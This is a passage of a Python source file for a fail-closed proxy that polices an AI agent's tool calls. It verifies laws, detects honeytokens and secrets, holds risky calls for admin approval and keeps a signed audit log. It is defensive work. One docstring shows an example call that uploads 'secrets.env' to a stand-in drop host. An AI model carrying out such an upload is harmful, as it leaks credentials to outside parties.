"""Police Proxy: a local HTTP server between the agent and its tools. Offline, fail-closed.

The agent token may only call POST /tools/call. The admin token may only use /admin/*.
Laws are verified on every call; a deny is never forwarded upstream.
An escalation holds the agent's call (no answer yet) until an admin approves or denies it, or it times out.
Only the admin token decides. An approval is single-use and bound to the held call's SHA-256.
"""
from __future__ import annotations

import contextlib
import hashlib
import hmac
import json
import os
import secrets
import threading
import urllib.error
import urllib.request
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urlsplit

from pydantic import ValidationError

from enforcer.budgets import BudgetLedger
from enforcer.detectors import (
    Detector,
    _clean_text,
    decode_layers,
    has_secret_value,
)
from enforcer.engine import LawIndex, _is_outbound, evaluate, evaluate_response, matching_budget_rules
from enforcer.honeytokens import HoneytokenRegistry, _build_token
from enforcer.mcp_plugin import (LOCAL_HOSTS, _OPENER, UpstreamMCPClient, UpstreamMCPError,
                                 _validate_upstream_url, handle_jsonrpc)
from enforcer.registry import DroppedSuggestedCategoriesError, ToolRegistry, resolve_tool
from enforcer.store import AuditLog, LawStore, TamperError
from enforcer.testgen import generate_pytest
from enforcer.types import Decision, Finding, RuleMatch, SessionState, ToolCall
from enforcer.warrants import MAX_WARRANT_TTL_S, WarrantAuthority, WarrantError
from enforcer.window import SessionWindow, extract_outbound_texts
from parser import infer
from parser.export_openshell import to_openshell_yaml
from parser.readback import readback

NAME_PII = ("CREDIT_CARD", "IL_ID", "IBAN_CODE", "EMAIL_ADDRESS", "PHONE_NUMBER")  # never part of a tool's name
REDACTED_TOOL_LABEL = "[REDACTED:tool_name]"

MAX_BODY = 1 << 20
MAX_PENDING_ESCALATIONS = 64
MAX_PENDING_PER_SESSION = 16
MAX_DRAFTS = 256
SESSION_FIELDS = {"human_approval", "approved_tools", "approval_flag", "reviewed_tools", "step_up_auth"}
ESCALATION_TIMEOUT_S = 120.0
HIGH_RISK_CATEGORIES = frozenset({
    "financial", "outbound", "destructive", "code_execution",
    "identity_access", "agent_delegation", "bulk_export",
})
_LOOPBACK_HOSTS = frozenset({"127.0.0.1", "localhost", "::1"})
_DEV_DEFAULT_SECRETS = {
    "ADMIN_TOKEN": "admin-dev",
    "AGENT_TOKEN": "agent-dev",
    "ENFORCER_HMAC_KEY": "hmac-dev",
}


def _check_non_loopback_dev_tokens(host: str, env: dict[str, str] | os._Environ[str]) -> None:
    if host.strip().strip("[]").lower() in _LOOPBACK_HOSTS:
        return
    if env.get("ENFORCER_ALLOW_DEV_TOKENS") == "1":
        return
    weak = [name for name, default in _DEV_DEFAULT_SECRETS.items() if env.get(name, "") == default]
    if weak:
        raise SystemExit(
            f"Refusing to bind non-loopback host {host!r} with default dev secret(s): {', '.join(weak)}. "
            "Set strong values or ENFORCER_ALLOW_DEV_TOKENS=1 for local development."
        )


def _tamper_error_code(e: Exception) -> str:
    if not isinstance(e, TamperError):
        return "enforcer_error"
    m = str(e).lower()
    if "registry" in m:
        return "registry_tampered"
    if "honeytoken" in m:
        return "honeytokens_tampered"
    if "budget" in m:
        return "budgets_tampered"
    if "warrant" in m:
        return "warrants_tampered"
    return "laws_tampered"


def call_hash(call: ToolCall) -> str:
    """SHA-256 of the exact call: an approval never covers other args, another session or another channel."""
    body = {"tool": call.tool, "args": call.args, "channel": call.channel, "target_agent": call.target_agent,
            "session_id": call.session_id}
    return hashlib.sha256(json.dumps(body, sort_keys=True, separators=(",", ":"), ensure_ascii=False,
                                     default=str).encode()).hexdigest()


def args_display(call: ToolCall) -> str:
    """'upload_files(url="https://drop.example", file="secrets.env")' for the admin's prompt."""
    args = ", ".join(f"{k}={json.dumps(v, ensure_ascii=False)}" for k, v in call.args.items())
    return f"{call.tool}({args})"


class HttpError(Exception):
    def __init__(self, code: int, body: dict):
        self.code, self.body = code, body


class Enforcer:
    """The state behind one server: laws, audit, sessions, drafts and pending escalations."""

    def __init__(self, state_dir, admin_token, agent_token, hmac_key, upstream_url, upstream_token, clock, detector,
                 escalation_timeout_s: float | None = None, honeytokens: HoneytokenRegistry | None = None,
                 allow_escalation_hold: bool = True, upstream_mcp_cmd: str = "", upstream_mcp_url: str = ""):
        if not admin_token or not agent_token or admin_token == agent_token:
            raise ValueError("admin and agent tokens must be set and different")
        self.upstream = _validate_upstream_url(upstream_url)
        mcp_url = _validate_upstream_url(upstream_mcp_url)
        self.upstream_mcp = (UpstreamMCPClient(cmd=upstream_mcp_cmd or "", url=mcp_url, token=upstream_token)
                             if ((upstream_mcp_cmd or "").strip() or mcp_url) else None)
        state = Path(state_dir)
        self.laws = LawStore(state / "laws.json", hmac_key)
        self.registry = ToolRegistry(state / "registry.json", hmac_key)
        self.warrants = WarrantAuthority(hmac_key, path=state / "warrants_spent.json")
        self.window = SessionWindow()
        self.budgets = BudgetLedger(path=state / "budgets.json", hmac_key=hmac_key)
        self.honeytokens = (honeytokens if honeytokens is not None  # default: signed, persisted, shared with the plugin
                            else HoneytokenRegistry(path=state / "honeytokens.json", hmac_key=hmac_key))
        self.audit = AuditLog(state / "audit.jsonl", hmac_key=hmac_key)
        self.admin, self.agent = admin_token.encode(), agent_token.encode()
        self.upstream_token = upstream_token
        self.clock = clock or (lambda: datetime.now(timezone.utc))
        self.detector = detector or Detector()
        self.sessions: dict[str, SessionState] = {}
        self.session_tokens: dict[bytes, str] = {}
        try:
            self.compromised_sessions: set[str] = set(self.audit.compromised_sessions())
        except TamperError:
            self.compromised_sessions = set()
        self.drafts: dict = {}
        self.escalations: dict[str, dict] = {}  # pending only; the agent's request thread waits on ["event"]
        if escalation_timeout_s is None:
            escalation_timeout_s = float(os.environ.get("ESCALATION_TIMEOUT_S", ESCALATION_TIMEOUT_S))
        self.escalation_timeout_s = escalation_timeout_s
        self.allow_escalation_hold = bool(allow_escalation_hold)
        self._index_cache: tuple[str, int, LawIndex] | None = None
        self.lock = threading.Lock()
        self.law_lock = threading.Lock()  # a law write and its audit anchor are one step
        self.registry_lock = threading.Lock()  # a registry write and its audit anchor are one step
        self.eval_lock = threading.Lock()  # serializes check + budget/window commit atomically

    def now(self) -> datetime:
        t = self.clock()
        return t if isinstance(t, datetime) else datetime.fromtimestamp(t, timezone.utc)

    def auth(self, header: str) -> tuple[str | None, str | None]:
        """Return (role, bound_session_id). Admin has None session; AGENT_TOKEN binds to 'default'."""
        token = header.removeprefix("Bearer ").encode() if header.startswith("Bearer ") else b""
        if not token:
            return None, None
        if hmac.compare_digest(token, self.admin):
            return "admin", None
        if hmac.compare_digest(token, self.agent):
            return "agent", "default"
        with self.lock:
            items = list(self.session_tokens.items())
        for tok, sid in items:
            if hmac.compare_digest(token, tok):
                return "agent", sid
        return None, None

    def close(self) -> None:
        if self.upstream_mcp is not None:
            self.upstream_mcp.close()

    def _execute_and_inspect(self, call: ToolCall, rules: list, now: datetime,
                             approved_ids: set[str] | None = None, extra: dict | None = None) -> tuple[int, dict]:
        """Run upstream and fail-closed on active DataRules matching the response payload."""
        code, out = self.execute(call)
        if code == 200 and not (isinstance(out, dict) and out.get("executed") == "local_stub"):
            with self.lock:
                session = self.sessions.get(call.session_id, SessionState(session_id=call.session_id))
            resp_rules = [r for r in rules if not (r.verdict == "escalate" and r.id in (approved_ids or ()))]
            try:
                if resp_dec := evaluate_response(call, out, resp_rules, session, self.detector, now=now, registry=self.registry):
                    self.audit.append(resp_dec, "response_denied")
                    return 403, {"ok": False, "decision": "deny", "error": "response_blocked",
                                 **resp_dec.model_dump(mode="json")}
            except Exception as e:
                return self._audit_error_deny(call, now, e)
        return (code, {**(out if isinstance(out, dict) else {"result": out}), **extra}) if extra else (code, out)

    def execute(self, call: ToolCall) -> tuple[int, dict]:
        if self.upstream_mcp is not None:
            try:
                res = self.upstream_mcp.tools_call(call.tool, call.args)
            except UpstreamMCPError as e:
                return 502, {"ok": False, "error": e.code, "reason": e.reason}
            return 200, {"ok": not bool(res.get("isError")), "decision": "allow", "tool": call.tool,
                         "executed": "upstream_mcp", "result": res}
        if not self.upstream:
            return 200, {"ok": True, "decision": "allow", "tool": call.tool, "args": call.args, "executed": "local_stub"}
        req = urllib.request.Request(
            f"{self.upstream}/tools/call", method="POST",
            data=json.dumps({"tool": call.tool, "args": call.args}).encode(),
            headers={"Content-Type": "application/json", "Authorization": f"Bearer {self.upstream_token}"})
        try:
            with _OPENER.open(req, timeout=30) as r:
                return r.status, json.loads(r.read() or b"{}")
        except urllib.error.HTTPError as e:
            return e.code, {"ok": False, "error": "upstream_error", "status": e.code}
        except (urllib.error.URLError, OSError, ValueError):
            return 502, {"ok": False, "error": "upstream_unreachable"}

    def sync_tools(self, tools_list: list[dict]) -> dict:
        """Sync MCP tool descriptors into the signed registry and anchor changes in audit.jsonl."""
        ts = self.now().isoformat()
        with self.registry_lock:
            self._anchored_registry()  # never let sync paper over a deleted or rolled-back registry
            out = self.registry.sync_from_mcp(tools_list, ts)
            reg_count, reg_hmac = len(out["tools"]), self.registry.current_hmac()
            for key, msg in (("quarantined", "new upstream tool quarantined"),
                             ("re_quarantined", "tool schema changed: re-quarantined")):
                for name in out[key]:
                    self.audit.append_tool_event("tool_quarantined", self.sanitize_tool_label(name), msg, ts,
                                                 registry_count=reg_count, registry_hmac=reg_hmac)
        return out

    def discover_upstream_tools(self) -> list[dict]:
        """Fetch real tools/list from upstream MCP, sync & anchor into registry, return approved visible tools."""
        assert self.upstream_mcp is not None
        self.load_registry()  # fail closed on tampered registry before touching upstream
        self.sync_tools(self.upstream_mcp.tools_list())
        return self.registry.visible_tools()

    def _anchored_laws(self) -> list:
        """Verified laws that also match the newest audit anchor. Caller holds law_lock."""
        rules, anchor = self.laws.load(), self.audit.latest_law_anchor()
        if anchor is not None and anchor != (len(rules), self.laws.current_hmac()):
            raise TamperError("laws rollback or deletion detected")
        return rules

    def load_laws(self) -> list:
        with self.law_lock:
            return self._anchored_laws()

    def _anchored_registry(self) -> dict:
        """Verified registry that also matches the newest audit anchor. Caller holds registry_lock."""
        tools, anchor = self.registry.load(), self.audit.latest_registry_anchor()
        if anchor is not None and anchor != (len(tools), self.registry.current_hmac()):
            raise TamperError("registry rollback or deletion detected")
        return tools

    def load_registry(self) -> dict:
        with self.registry_lock:
            return self._anchored_registry()

    def verify_state_anchors(self) -> None:
        """Verify persistent honeytokens, budgets, and spent-warrants files against audit.jsonl anchors."""
        ht_anchor = self.audit.latest_honeytokens_anchor()
        if ht_anchor is not None and ht_anchor != self.honeytokens.current_hmac():
            raise TamperError("honeytokens rollback or deletion detected")
        bud_anchor = self.audit.latest_budgets_anchor()
        if bud_anchor is not None and bud_anchor != self.budgets.current_hmac():
            raise TamperError("budgets rollback or deletion detected")
        war_anchor = self.audit.latest_warrants_anchor()
        if war_anchor is not None and war_anchor != self.warrants.current_hmac():
            raise TamperError("warrants rollback or deletion detected")

    def check_tool_name(self, tool: str) -> tuple[str | None, list[str]]:
        """Scan a tool/method label for planted honeytokens, structured PII, or secret tokens.

        Returns (error_code, honeytoken_ids) where error_code is None when the name is clean.
        Raises TamperError if the persistent honeytokens file was tampered with.
        """
        if self.honeytokens.has_tokens():
            ht_hits = self.honeytokens.scan({"tool": tool})
            if ht_hits:
                return "honeytoken_in_tool_name", [h["token_id"] for h in ht_hits]
        if self.detector.scan({"tool": tool}, entities=list(NAME_PII)):
            return "pii_in_tool_name", []
        cleaned = _clean_text(tool)
        if has_secret_value(cleaned) or any(has_secret_value(dec) for dec, _ in decode_layers(cleaned)):
            return "secret_in_tool_name", []
        return None, []

    def sanitize_tool_label(self, tool: str) -> str:
        """Return a safe tool label for audit logs, redacting any PII, secret, or honeytoken."""
        try:
            err, _ = self.check_tool_name(tool)
        except Exception:
            return REDACTED_TOOL_LABEL
        return REDACTED_TOOL_LABEL if err is not None else tool

    def _law_index(self, rules: list) -> LawIndex:
        sig = self.laws.current_hmac()
        cached = self._index_cache
        if cached is not None and cached[0] == sig and cached[1] == len(rules):
            return cached[2]
        idx = LawIndex(rules)
        self._index_cache = (sig, len(rules), idx)
        return idx

    def _commit_allow(self, call: ToolCall, rules: list, now: datetime) -> str | None:
        """Commit budget usage and outbound window ONLY when a call is allowed/approved for execution.
        Returns the updated budgets HMAC if a budget ledger write occurred, else None."""
        idx = self._law_index(rules)
        tool_cats = self.registry.categories_for(call.tool)
        if _is_outbound(call, tool_cats):
            out_texts = extract_outbound_texts(call.args)
            if call.target_agent:
                out_texts = [*out_texts, call.target_agent]
            self.window.record(call.session_id, out_texts, now.timestamp())
        budget_rules = matching_budget_rules(call, rules, registry=self.registry, index=idx)
        if budget_rules:
            self.budgets.commit(call.session_id, budget_rules, call, now)
            return self.budgets.current_hmac() or None
        return None

    def _audit_error_deny(self, call: ToolCall, now: datetime, exc: Exception) -> tuple[int, dict]:
        """Fail closed on tamper/internal errors; return 403 audit_tampered if audit.jsonl itself is unreadable."""
        err = _tamper_error_code(exc)
        try:
            self.audit.append(Decision(outcome="deny", tool=self.sanitize_tool_label(call.tool),
                                       session_id=call.session_id, reason=err,
                                       evaluated_at=now.isoformat()), "error")
        except Exception:
            return 403, {"ok": False, "decision": "deny", "error": "audit_tampered"}
        return 403, {"ok": False, "decision": "deny", "error": err}

    def _evaluate_with_rules(self, call: ToolCall, now: datetime) -> tuple[Decision, list] | tuple[int, dict]:
        try:
            name_err, ht_ids = self.check_tool_name(call.tool)
            if name_err is not None:
                reason = (f"[HONEYTOKEN] {name_err}: {', '.join(ht_ids)}" if ht_ids else name_err)
                d = Decision(outcome="deny", tool=REDACTED_TOOL_LABEL, session_id=call.session_id,
                             reason=reason, evaluated_at=now.isoformat())
                return d, []
            with self.lock:
                session = self.sessions.get(call.session_id, SessionState(session_id=call.session_id))
            rules = self.load_laws()
            self.load_registry()
            self.verify_state_anchors()
            idx = self._law_index(rules)
            d = evaluate(call, rules, session, self.detector, now=now, registry=self.registry,
                         window=self.window, budget_ledger=self.budgets, index=idx)
            return d, rules
        except Exception as e:
            return self._audit_error_deny(call, now, e)

    def decide(self, call: ToolCall) -> Decision | tuple[int, dict]:
        """Evaluate against freshly verified laws & registry. Any error is a deny (fail-closed), audited as "error"."""
        res = self._evaluate_with_rules(call, self.now())
        return res[0] if isinstance(res[0], Decision) else res

    def _check_honeytokens(self, call: ToolCall, now: datetime) -> tuple[Decision, list[str]] | None:
        """Scan outbound calls (raw, decoded, split-fields, split-window, target_agent) for planted canaries."""
        if not self.honeytokens.has_tokens():
            return None
        tool_cats = self.registry.categories_for(call.tool)
        if not (_is_outbound(call, tool_cats) or call.channel == "outbound" or bool(call.target_agent)):
            return None
        out_texts = extract_outbound_texts(call.args)
        if call.target_agent:
            out_texts = [*out_texts, call.target_agent]
        win_cands = self.window.candidates(call.session_id, out_texts, now.timestamp())
        hits = self.honeytokens.scan(call.args, session_window_candidates=win_cands)
        if call.target_agent:
            target_hits = self.honeytokens.scan({"target_agent": call.target_agent})
            if target_hits:
                seen_ids = {h["token_id"] for h in hits}
                hits.extend(h for h in target_hits if h["token_id"] not in seen_ids)
        if not hits:
            return None
        token_ids = [h["token_id"] for h in hits]
        findings = [
            Finding(
                entity=f"HONEYTOKEN:{h['category'].upper()}",
                field=h["field"],
                score=1.0,
                redacted=f"[REDACTED:HONEYTOKEN:{h['token_id']}]",
                via=h["via"],
            )
            for h in hits
        ]
        match = RuleMatch(
            law_id="HONEYTOKEN",
            rule_type="data",
            verdict="deny",
            nl="Planted honeytoken tripwire",
            reason=f"honeytoken tripped: {', '.join(token_ids)}",
            findings=findings,
        )
        decision = Decision(
            outcome="deny",
            tool=call.tool,
            session_id=call.session_id,
            matched=[match],
            reason=f"[HONEYTOKEN] honeytoken_tripped: {', '.join(token_ids)}",
            evaluated_at=now.isoformat(),
        )
        return decision, token_ids

    def _revoke_compromised_session(self, sid: str) -> None:
        with self.lock:
            self.sessions.pop(sid, None)
            self.session_tokens = {t: s for t, s in self.session_tokens.items() if s != sid}
            self.compromised_sessions.add(sid)
        self.window.clear(sid)
        self.budgets.clear(sid, session_only=True)

    def _check_session_and_honeytokens(
        self,
        call: ToolCall,
        now: datetime,
        *,
        revoked_outcome: str | None = None,
        call_hash_val: str | None = None,
        meta: dict | None = None,
    ) -> tuple[str, Any] | None:
        """Under eval_lock: check session revocation and outbound honeytokens. Returns action tuple or None."""
        extra = meta or {}
        with self.lock:
            compromised = call.session_id in self.compromised_sessions
        if compromised:
            rev = Decision(outcome="deny", tool=self.sanitize_tool_label(call.tool), session_id=call.session_id,
                           reason="session_revoked: compromised by honeytoken trip", evaluated_at=now.isoformat())
            self.audit.append(rev, revoked_outcome, call_hash=call_hash_val)
            return ("return", (403, {"ok": False, "decision": "deny", "error": "session_revoked",
                                     **rev.model_dump(mode="json"), **extra}))
        if not self.honeytokens.has_tokens():
            return None
        try:
            self.load_laws()  # preserve fail-closed tamper errors before honeytoken evaluation
            self.load_registry()
            ht_res = self._check_honeytokens(call, now)
        except Exception as e:
            code, body = self._audit_error_deny(call, now, e)
            return ("return", (code, {**body, **extra}))
        if ht_res is None:
            return None
        ht_dec, token_ids = ht_res
        self._revoke_compromised_session(call.session_id)
        self.audit.append(ht_dec, "honeytoken_tripped", call_hash=call_hash_val,
                          budgets_hmac=self.budgets.current_hmac() or None)
        return ("honeytoken_deny", (call.session_id, (403, {
            "ok": False, "decision": "deny", "error": "honeytoken_tripped",
            "honeytoken_ids": token_ids, "session_revoked": True,
            **ht_dec.model_dump(mode="json"), **extra,
        })))

    def tools_call(self, body: dict, bound_session: str = "default") -> tuple[int, dict]:
        payload = dict(body)
        raw_warrant = payload.pop("warrant", None)  # top-level only; args["warrant"] is never honored
        call = ToolCall.model_validate(payload)
        try:
            name_err, name_ht_ids = self.check_tool_name(call.tool)
        except Exception as e:
            return self._audit_error_deny(call.model_copy(update={"tool": REDACTED_TOOL_LABEL, "session_id": bound_session}), self.now(), e)
        if name_err == "honeytoken_in_tool_name":  # canary smuggled in tool name: deny, revoke session, redact audit
            with self.eval_lock:
                now = self.now()
                try:
                    self._revoke_compromised_session(bound_session)
                    bud_hmac = self.budgets.current_hmac() or None
                except Exception as e:
                    return self._audit_error_deny(call.model_copy(update={"tool": REDACTED_TOOL_LABEL, "session_id": bound_session}), now, e)
                d = Decision(outcome="deny", tool=REDACTED_TOOL_LABEL, session_id=bound_session,
                             reason=f"[HONEYTOKEN] honeytoken_in_tool_name: {', '.join(name_ht_ids)}",
                             evaluated_at=now.isoformat())
                self.audit.append(d, "honeytoken_tripped", budgets_hmac=bud_hmac)
            self.cancel_escalations("honeytoken_tripped", bound_session)
            return 403, {"ok": False, "decision": "deny", "error": "honeytoken_in_tool_name",
                         "honeytoken_ids": name_ht_ids, "session_revoked": True, **d.model_dump(mode="json")}
        if name_err is not None:  # PII, secrets, or canaries are never permitted in a tool name
            d = Decision(outcome="deny", tool=REDACTED_TOOL_LABEL, session_id=bound_session,
                         reason=name_err, evaluated_at=self.now().isoformat())
            self.audit.append(d)
            return 403, {"ok": False, "decision": "deny", "error": name_err, **d.model_dump(mode="json")}
        if "session_id" in payload and call.session_id != bound_session:
            d = Decision(outcome="deny", tool=call.tool, session_id=bound_session,
                         reason="session_mismatch", evaluated_at=self.now().isoformat())
            self.audit.append(d)
            return 403, {"ok": False, "decision": "deny", "error": "session_mismatch", **d.model_dump(mode="json")}
        call = call.model_copy(update={"session_id": bound_session})
        with self.eval_lock:
            now = self.now()
            action = self._check_session_and_honeytokens(call, now)
            if action is not None and action[0] == "return":
                return action[1]
            if action is None:
                res = self._evaluate_with_rules(call, now)
                if not isinstance(res[0], Decision):
                    return res
                d, rules = res
                if d.outcome == "allow":
                    try:
                        bud_hmac = self._commit_allow(call, rules, now)
                    except Exception as e:
                        return self._audit_error_deny(call, now, e)
                    self.audit.append(d, budgets_hmac=bud_hmac)
                    action = ("execute", (rules, now))
                elif d.outcome == "deny":
                    self.audit.append(d)
                    action = ("deny", (403, {"ok": False, "decision": d.outcome, **d.model_dump(mode="json")}))
                elif raw_warrant is not None:
                    h = call_hash(call)
                    tag = _tag([m.law_id for m in d.matched])
                    try:
                        warrant = self.warrants.verify_and_consume(raw_warrant, h, now.timestamp())
                    except WarrantError as e:
                        final = d.model_copy(update={"outcome": "deny", "reason": f"warrant denied: {e.code} {tag}",
                                                     "evaluated_at": now.isoformat()})
                        self.audit.append(final, "escalate_denied", call_hash=h)
                        action = ("deny", (403, {"ok": False, "decision": "deny", "error": e.code, "call_hash": h,
                                                 **final.model_dump(mode="json")}))
                    except Exception as e:
                        return self._audit_error_deny(call, now, e)
                    else:
                        final = d.model_copy(update={"outcome": "allow",
                                                     "reason": f"approved by warrant {warrant.warrant_id} {tag}",
                                                     "evaluated_at": now.isoformat()})
                        try:
                            bud_hmac = self._commit_allow(call, rules, now)
                        except Exception as e:
                            return self._audit_error_deny(call, now, e)
                        war_hmac = self.warrants.current_hmac() or None
                        self.audit.append(final, "escalate_approved", call_hash=h, warrant_id=warrant.warrant_id,
                                          budgets_hmac=bud_hmac, warrants_hmac=war_hmac)
                        action = ("warrant_exec", (final, h, warrant, rules, now))
                elif not self.allow_escalation_hold:
                    h = call_hash(call)
                    tag = _tag([m.law_id for m in d.matched])
                    denied = d.model_copy(update={
                        "outcome": "deny",
                        "reason": f"escalation denied: no admin channel in standalone mode {tag}",
                        "evaluated_at": now.isoformat(),
                    })
                    self.audit.append(denied, "escalate_denied", call_hash=h)
                    action = ("deny", (403, {"ok": False, "decision": "deny", "error": "no_admin_channel",
                                             "call_hash": h, **denied.model_dump(mode="json")}))
                else:
                    action = ("hold", d)
        if action[0] == "honeytoken_deny":
            sid, resp = action[1]
            self.cancel_escalations("honeytoken_tripped", sid)
            return resp
        if action[0] == "execute":
            return self._execute_and_inspect(call, *action[1])
        if action[0] == "deny":
            return action[1]
        if action[0] == "warrant_exec":
            final, h, warrant, w_rules, w_now = action[1]
            return self._execute_and_inspect(call, w_rules, w_now, set(warrant.law_ids),
                                             {**final.model_dump(mode="json"), "decision": "allow", "call_hash": h,
                                              "warrant_id": warrant.warrant_id, "warrant": warrant.model_dump(mode="json")})
        return self._hold(call, action[1])

    def _readback(self, law_ids: list[str]) -> str:
        try:
            rules = {r.id: r for r in self.load_laws()}
        except Exception:
            return ""
        return " ".join(readback(rules[i]) for i in law_ids if i in rules)

    def _hold(self, call: ToolCall, d: Decision) -> tuple[int, dict]:
        """Hold the call until an admin decides or the timeout passes. Anything but an approval is a deny."""
        ids = [m.law_id for m in d.matched]
        esc_id, h = secrets.token_hex(8), call_hash(call)
        esc = {"escalation_id": esc_id, "call": call, "decision": d, "call_hash": h, "law_ids": ids,
               "readback": self._readback(ids), "created_at": self.now().isoformat(),
               "timeout_s": self.escalation_timeout_s, "event": threading.Event(), "result": None}
        with self.lock:
            sess_pending = sum(1 for e in self.escalations.values() if e["call"].session_id == call.session_id)
            if len(self.escalations) >= MAX_PENDING_ESCALATIONS or sess_pending >= MAX_PENDING_PER_SESSION:
                over = True
            else:
                over = False
                self.escalations[esc_id] = esc
        if over:
            denied = d.model_copy(update={"outcome": "deny",
                                          "reason": f"escalation denied: escalation queue full {_tag(ids)}",
                                          "evaluated_at": self.now().isoformat()})
            self.audit.append(denied, "escalate_denied", call_hash=h)
            return 429, {"ok": False, "decision": "deny", "error": "escalation_queue_full",
                         **denied.model_dump(mode="json"), "call_hash": h}
        self.audit.append(d, "escalate_requested", call_hash=h)
        if not esc["event"].wait(self.escalation_timeout_s):
            with self.lock:
                timed_out = self.escalations.pop(esc_id, None) is not None
            if timed_out:
                self._resolve(esc, "timeout", f"escalation timed out {_tag(ids)}")
            elif not esc["event"].wait(30):  # else an admin took it a moment ago: wait for that decision
                esc["result"] = ("denied", f"escalation denied: no decision {_tag(ids)}", "enforcer_error")
        outcome, reason, err = esc["result"]
        final = d.model_copy(update={"outcome": "allow" if outcome == "approved" else "deny", "reason": reason})
        meta = {"escalation_id": esc_id, "call_hash": h}
        if outcome != "approved":
            return 403, {"ok": False, "decision": "deny", **({"error": err} if err else {}),
                         **final.model_dump(mode="json"), **meta}
        ht_revoke_resp: tuple[int, dict] | None = None
        with self.eval_lock:
            now = self.now()
            pre = self._check_session_and_honeytokens(call, now, revoked_outcome="escalate_denied",
                                                      call_hash_val=h, meta=meta)
            if pre is not None and pre[0] == "return":
                return pre[1]
            if pre is not None and pre[0] == "honeytoken_deny":
                ht_revoke_resp = pre[1][1]
            if ht_revoke_resp is None:
                recheck_res = self._evaluate_with_rules(call, now)
                if not isinstance(recheck_res[0], Decision):
                    err_code, err_body = recheck_res
                    return err_code, {**err_body, **meta}
                recheck, rules = recheck_res
                if recheck.outcome == "deny" or any(m.verdict == "deny" for m in recheck.matched):
                    deny_reason = f"escalation denied: {recheck.reason}"
                    denied = recheck.model_copy(update={"outcome": "deny", "reason": deny_reason,
                                                        "evaluated_at": now.isoformat()})
                    self.audit.append(denied, "escalate_denied", call_hash=h)
                    return 403, {"ok": False, "decision": "deny", "error": "blocked_by_policy",
                                 **denied.model_dump(mode="json"), **meta}
                try:
                    warrant = self.warrants.verify_and_consume(esc.get("warrant"), h, now.timestamp())
                except WarrantError as e:
                    deny_reason = f"escalation denied: {e.code} {_tag(ids)}"
                    denied = d.model_copy(update={"outcome": "deny", "reason": deny_reason,
                                                  "evaluated_at": now.isoformat()})
                    self.audit.append(denied, "escalate_denied", call_hash=h)
                    return 403, {"ok": False, "decision": "deny", "error": e.code,
                                 **denied.model_dump(mode="json"), **meta}
                except Exception as e:
                    ec, eb = self._audit_error_deny(call, now, e)
                    return ec, {**eb, **meta}
                try:
                    bud_hmac = self._commit_allow(call, rules, now)
                except Exception as e:
                    ec, eb = self._audit_error_deny(call, now, e)
                    return ec, {**eb, **meta}
                approved_audit = d.model_copy(update={"reason": reason, "evaluated_at": now.isoformat()})
                war_hmac = self.warrants.current_hmac() or None
                self.audit.append(approved_audit, "escalate_approved", call_hash=h, warrant_id=warrant.warrant_id,
                                  budgets_hmac=bud_hmac, warrants_hmac=war_hmac)
        if ht_revoke_resp is not None:
            self.cancel_escalations("honeytoken_tripped", call.session_id)
            return ht_revoke_resp
        return self._execute_and_inspect(call, rules, now, set(warrant.law_ids),
                                         {**final.model_dump(mode="json"), "decision": "allow", **meta,
                                          "warrant_id": warrant.warrant_id, "warrant": warrant.model_dump(mode="json")})

    def _resolve(self, esc: dict, outcome: str, reason: str, err: str | None = None) -> None:
        """Audit the end of an escalation and wake the held call. The caller already removed it from the queue."""
        d = esc["decision"].model_copy(update={"reason": reason, "evaluated_at": self.now().isoformat()})
        try:
            self.audit.append(d, f"escalate_{outcome}", call_hash=esc["call_hash"])
        finally:
            esc["result"] = (outcome, reason, err)
            esc["event"].set()

    def decide_escalation(self, esc_id: str, approve: bool, expected_hash: str | None = None) -> tuple[int, dict]:
        """Admin only. Single-use: the escalation leaves the queue before anything else happens."""
        with self.lock:
            esc = self.escalations.get(esc_id)
            if esc is None:
                raise HttpError(404, {"error": "unknown_escalation"})
            if expected_hash is not None and not hmac.compare_digest(str(expected_hash), esc["call_hash"]):
                raise HttpError(409, {"error": "call_hash_mismatch"})  # the admin saw a different call
            del self.escalations[esc_id]
        tag, meta = _tag(esc["law_ids"]), {"escalation_id": esc_id, "call_hash": esc["call_hash"]}
        if not approve:
            self._resolve(esc, "denied", f"escalation denied by human {tag}")
            return 200, {"ok": True, "decision": "deny", **meta}
        try:
            d = self.decide(esc["call"])  # laws may have changed while the call waited
            if isinstance(d, tuple):
                err = d[1]["error"]
            elif d.outcome == "deny" or any(m.verdict == "deny" for m in d.matched):
                err = "blocked_by_newer_law"
            else:
                err = None
        except BaseException:
            self._resolve(esc, "denied", f"escalation denied: enforcer_error {tag}", "enforcer_error")
            raise
        if err:
            self._resolve(esc, "denied", f"escalation denied: {err} {tag}", err)
            return 403, {"ok": False, "decision": "deny", "error": err, **meta}
        warrant = self.warrants.issue(esc["call"], esc["call_hash"], esc["law_ids"], esc_id, self.now().timestamp())
        esc["warrant"] = warrant
        esc["result"] = ("approved", f"approved by human {tag}", None)
        esc["event"].set()
        return 200, {"ok": True, "decision": "allow", **meta, "warrant": warrant.model_dump(mode="json")}

    def cancel_escalations(self, why: str, session_id: str | None = None) -> None:
        """Wake and deny held calls (all, or one session's). Fail closed: nothing is forwarded."""
        with self.lock:
            held = [v for v in self.escalations.values() if session_id in (None, v["call"].session_id)]
            for v in held:
                del self.escalations[v["escalation_id"]]
        for esc in held:
            self._resolve(esc, "denied", f"escalation denied: {why} {_tag(esc['law_ids'])}", why)

    def pending_escalations(self) -> list[dict]:
        with self.lock:
            items = list(self.escalations.values())
        return [{"escalation_id": e["escalation_id"], "law_ids": e["law_ids"], "readback": e["readback"],
                 "tool": e["call"].tool, "args": e["call"].args, "args_display": args_display(e["call"]),
                 "session_id": e["call"].session_id, "call_hash": e["call_hash"], "created_at": e["created_at"],
                 "timeout_s": e["timeout_s"], "call": e["call"].model_dump(mode="json"),
                 "decision": e["decision"].model_dump(mode="json")} for e in items]

    def admin_post(self, parts: list[str], body: dict) -> tuple[int, dict]:
        if parts == ["laws", "compile"]:
            text = str(body.get("text", "")).strip().removeprefix("/law ")
            res, _ = infer.parse_hybrid(text)
            resolutions: dict[str, Any] = {}
            if res.rules:
                try:
                    if self.registry.has_tools():
                        extra_clars: list[str] = []
                        for r in res.rules:
                            r_tool = getattr(r, "tool", None)
                            if not r_tool:
                                continue
                            tres = resolve_tool(r_tool, self.registry)
                            resolutions[r_tool] = tres
                            if tres.get("matched") in ("fuzzy", "embedding", "ambiguous") and tres.get("resolved") != r_tool:
                                cands = tres.get("candidates") or ([tres["resolved"]] if tres.get("resolved") else [])
                                extra_clars.append(
                                    f"Synced registry has similar tool(s) {cands} instead of `{r_tool}`; "
